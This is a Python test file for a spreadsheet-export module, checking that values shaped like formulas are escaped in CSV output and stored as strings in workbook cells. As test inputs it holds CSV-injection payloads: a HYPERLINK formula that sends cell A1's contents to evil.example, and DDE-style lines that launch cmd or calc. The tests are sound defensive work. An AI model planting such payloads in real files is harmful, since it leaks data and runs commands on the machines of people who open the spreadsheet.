"""Names of other companies stay text in an export, also when they look like a formula."""

import io

import pytest
from openpyxl import Workbook, load_workbook

from gorbusha.core.documents.spreadsheets import append_row, csv_text

EVIL = '=HYPERLINK("https://evil.example/?c="&A1,"iPhone 17")'


@pytest.mark.parametrize(
    "text", [EVIL, "+cmd|' /C calc'!A0", "-2+3+cmd|'x'!A0", "@SUM(A1)", "\t=1"]
)
def test_a_formula_in_csv_is_marked_as_text(text: str) -> None:
    assert csv_text(text) == f"'{text}"


@pytest.mark.parametrize("text", ["iPhone 17", "-12.50", "+7 (999) 123-45-67", "", "128GB = 1"])
def test_numbers_phones_and_names_are_left_alone(text: str) -> None:
    assert csv_text(text) == text


def test_a_formula_in_a_workbook_cell_is_stored_as_a_string() -> None:
    workbook = Workbook()
    sheet = workbook.create_sheet("Catalogue")
    append_row(sheet, [EVIL, "iPhone 17", 5])
    data = io.BytesIO()
    workbook.save(data)

    row = next(load_workbook(io.BytesIO(data.getvalue()))["Catalogue"].iter_rows())

    assert [(cell.value, cell.data_type) for cell in row] == [
        (EVIL, "s"),
        ("iPhone 17", "s"),
        (5, "n"),
    ]
